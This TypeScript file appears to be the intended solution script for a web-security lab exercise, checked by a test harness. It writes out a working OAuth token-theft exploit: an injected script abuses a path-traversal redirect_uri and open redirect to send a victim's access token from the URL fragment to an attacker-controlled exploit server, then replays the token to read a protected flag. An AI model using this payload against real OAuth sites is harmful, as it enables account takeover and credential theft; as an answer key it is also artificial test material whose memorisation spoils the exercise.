import { assert, type Ctx } from '../../cli/harness.ts';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};
const attack = (redirectUri: string) =>
  "<script>if(location.hash){fetch('/c?'+location.hash.slice(1))}else{location.href='https://id.sso.example/authorize?client_id=web&response_type=token&redirect_uri=" +
  encodeURIComponent(redirectUri) +
  "'}</script>";

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const res = await deliver(
    c,
    attack('https://app.northwind.example/oauth/../go?to=https://exploit.attacker.example/exploit'),
  );
  const token = /access_token=([0-9a-f]+)/.exec(res.text)![1]!;
  const r = await c.req('/site/api/me', { headers: { authorization: 'Bearer ' + token } });
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
